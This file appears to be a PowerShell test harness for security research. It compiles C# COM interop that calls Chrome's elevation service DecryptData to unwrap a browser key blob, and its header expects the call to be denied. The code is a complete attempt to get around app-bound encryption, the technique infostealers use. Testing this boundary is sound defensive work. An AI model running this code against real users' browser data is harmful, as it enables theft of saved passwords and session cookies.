# =====================================================================
# lolbas_decrypt.ps1
#
# A1 LOLBAS confirmation. Invoked by AbeA1LolbasPowershellExperiment.cs
# as: powershell.exe -File lolbas_decrypt.ps1 -BlobPath <path-to-b64>
#
# Prints four lines on stdout:
#   STAGE=CallDecryptData(lastError=203)
#   HRESULT=0x8004A007
#   LASTERROR=203
#   KEYB64=
# =====================================================================

param(
    [Parameter(Mandatory=$true)]
    [string]$BlobPath
)

# 64-bit guard: the elevation CLSID is only registered in the 64-bit hive.
if (-not [Environment]::Is64BitProcess) {
    Write-Output "STAGE=Preflight"
    Write-Output "HRESULT=0x80040154"
    Write-Output "LASTERROR=32bit-host"
    Write-Output "KEYB64="
    exit 1
}

$ErrorActionPreference = "Stop"

# NOTE: Add-Type in PowerShell 5.1 compiles with the C# 5 compiler.
# C# 6+ features (string interpolation $"", expression-bodied members,
# null-conditional operators, etc.) are NOT available inside this
# here-string. Keep the C# to C# 5 syntax.
Add-Type -TypeDefinition @'
using System;
using System.Runtime.InteropServices;

public static class ComNative
{
    public const int COINIT_APARTMENTTHREADED = 0x2;
    public const int RPC_E_CHANGED_MODE = unchecked((int)0x80010106);
    public const uint CLSCTX_LOCAL_SERVER = 0x4;
    public const uint RPC_C_AUTHN_DEFAULT = 0xFFFFFFFF;
    public const uint RPC_C_AUTHZ_DEFAULT = 0xFFFFFFFF;
    public const uint RPC_C_AUTHN_LEVEL_PKT_PRIVACY = 6;
    public const uint RPC_C_IMP_LEVEL_IMPERSONATE = 3;
    public const uint EOAC_DYNAMIC_CLOAKING = 0x40;

    [DllImport("ole32.dll", PreserveSig = true)]
    public static extern int CoInitializeEx(IntPtr pvReserved, uint dwCoInit);

    [DllImport("ole32.dll", PreserveSig = true)]
    public static extern int CoCreateInstance(
        ref Guid rclsid, IntPtr pUnkOuter, uint dwClsContext,
        ref Guid riid, out IntPtr ppv);

    [DllImport("ole32.dll", PreserveSig = true)]
    public static extern int CoSetProxyBlanket(
        IntPtr pProxy, uint dwAuthnSvc, uint dwAuthzSvc,
        IntPtr pServerPrincName, uint dwAuthnLevel, uint dwImpLevel,
        IntPtr pAuthInfo, uint dwCapabilities);

    [DllImport("oleaut32.dll", SetLastError = true)]
    public static extern IntPtr SysAllocStringByteLen(byte[] psz, uint len);

    [DllImport("oleaut32.dll", SetLastError = true)]
    public static extern uint SysStringByteLen(IntPtr bstr);

    [DllImport("oleaut32.dll")]
    public static extern void SysFreeString(IntPtr bstr);

    [ComImport]
    [Guid("1BF5208B-295F-4992-B5F4-3A9BB6494838")]
    [InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
    public interface IElevatorChrome
    {
        void RunRecoveryCRXElevated(
            [MarshalAs(UnmanagedType.LPWStr)] string crxPath,
            [MarshalAs(UnmanagedType.LPWStr)] string browserAppId,
            [MarshalAs(UnmanagedType.LPWStr)] string browserVersion,
            [MarshalAs(UnmanagedType.LPWStr)] string sessionId,
            uint callerProcId,
            out UIntPtr procHandle);

        void EncryptData(
            uint protectionLevel,
            [MarshalAs(UnmanagedType.BStr)] string plaintext,
            [MarshalAs(UnmanagedType.BStr)] out string ciphertext,
            out uint lastError);

        void DecryptData(IntPtr ciphertext, out IntPtr plaintext, out uint lastError);

        void RunIsolatedChrome();
        void AcceptInvitation();
    }

    public static string[] Run(byte[] wrappedKey)
    {
        // Step 1 — CoInitializeEx
        // S_OK = 0, S_FALSE = 1, RPC_E_CHANGED_MODE = 0x80010106
        // all indicate COM is usable on this thread.
        int initResult = CoInitializeEx(
            IntPtr.Zero, COINIT_APARTMENTTHREADED);

        if (initResult != 0 &&
            initResult != 1 &&
            initResult != RPC_E_CHANGED_MODE)
        {
            return new string[] {
                "CallDecryptData(CoInitializeEx)",
                "0x" + initResult.ToString("X8"),
                "",
                ""
            };
        }

        // Step 2 — CoCreateInstance
        var clsid = new Guid("708860E0-F641-4611-8895-7D867DD3675B");
        var iid = new Guid("1BF5208B-295F-4992-B5F4-3A9BB6494838");

        IntPtr createdPtr;
        int createResult = CoCreateInstance(
            ref clsid, IntPtr.Zero, CLSCTX_LOCAL_SERVER,
            ref iid, out createdPtr);

        if (createResult != 0)
        {
            return new string[] {
                "CallDecryptData(CoCreateInstance)",
                "0x" + createResult.ToString("X8"),
                "",
                ""
            };
        }

        // Step 3 — CoSetProxyBlanket
        int blanketResult = CoSetProxyBlanket(
            createdPtr,
            RPC_C_AUTHN_DEFAULT,
            RPC_C_AUTHZ_DEFAULT,
            new IntPtr(-1),                     // COLE_DEFAULT_PRINCIPAL
            RPC_C_AUTHN_LEVEL_PKT_PRIVACY,
            RPC_C_IMP_LEVEL_IMPERSONATE,
            IntPtr.Zero,
            EOAC_DYNAMIC_CLOAKING);

        if (blanketResult != 0)
        {
            return new string[] {
                "CallDecryptData(CoSetProxyBlanket)",
                "0x" + blanketResult.ToString("X8"),
                "",
                ""
            };
        }

        // Step 4 — cast the interface pointer
        IElevatorChrome chrome =
            (IElevatorChrome)Marshal.GetObjectForIUnknown(createdPtr);

        IntPtr bstrIn = IntPtr.Zero;
        IntPtr bstrOut = IntPtr.Zero;
        uint lastError = 0;

        try
        {
            // Step 5 — allocate input BSTR
            bstrIn = SysAllocStringByteLen(
                wrappedKey, (uint)wrappedKey.Length);

            if (bstrIn == IntPtr.Zero)
            {
                return new string[] {
                    "CallDecryptData(BstrAllocFailed)",
                    "0x8007000E",
                    "",
                    ""
                };
            }

            // Step 6 — the boundary test
            chrome.DecryptData(bstrIn, out bstrOut, out lastError);

            if (bstrOut == IntPtr.Zero)
            {
                return new string[] {
                    "CallDecryptData(lastError=" + lastError + ")",
                    "0x80004005",
                    lastError.ToString(),
                    ""
                };
            }

            // Step 7 — copy the returned key out
            uint byteLen = SysStringByteLen(bstrOut);
            byte[] key = new byte[byteLen];
            Marshal.Copy(bstrOut, key, 0, (int)byteLen);

            return new string[] {
                "CallDecryptData",
                "0x00000000",
                lastError.ToString(),
                Convert.ToBase64String(key)
            };
        }
        catch (COMException ex)
        {
            return new string[] {
                "CallDecryptData(lastError=" + lastError + ")",
                "0x" + ex.HResult.ToString("X8"),
                lastError.ToString(),
                ""
            };
        }
        finally
        {
            if (bstrIn != IntPtr.Zero) SysFreeString(bstrIn);
            if (bstrOut != IntPtr.Zero) SysFreeString(bstrOut);
        }
    }
}
'@

# ---- format HRESULT as "0xXXXXXXXX" ----
function Format-HResult {
    param([int32]$HResult)
    $unsigned = [BitConverter]::ToUInt32(
        [BitConverter]::GetBytes($HResult), 0)
    return ("0x{0:X8}" -f $unsigned)
}

function Write-Result {
    param(
        [string]$Stage,
        [int32]$HResult,
        [string]$LastError = "",
        [string]$Key = ""
    )
    Write-Output "STAGE=$Stage"
    Write-Output "HRESULT=$(Format-HResult $HResult)"
    Write-Output "LASTERROR=$LastError"
    Write-Output "KEYB64=$Key"
}

# ---- read the blob ----
$blobB64 = (Get-Content -Path $BlobPath -Raw).Trim()
$wrappedKey = [Convert]::FromBase64String($blobB64)

if ($null -eq $wrappedKey -or $wrappedKey.Length -eq 0) {
    Write-Result "CallDecryptData(InputValidation)" `
        ([int32]0x80070057)
    exit 1
}

# ---- invoke the ported method ----
try {
    $r = [ComNative]::Run($wrappedKey)
    Write-Output "STAGE=$($r[0])"
    Write-Output "HRESULT=$($r[1])"
    Write-Output "LASTERROR=$($r[2])"
    Write-Output "KEYB64=$($r[3])"
    exit 0
}
catch {
    Write-Output "STAGE=ScriptException"
    Write-Output "HRESULT=0x80004005"
    Write-Output "LASTERROR=$($_.Exception.Message)"
    Write-Output "KEYB64="
    exit 1
}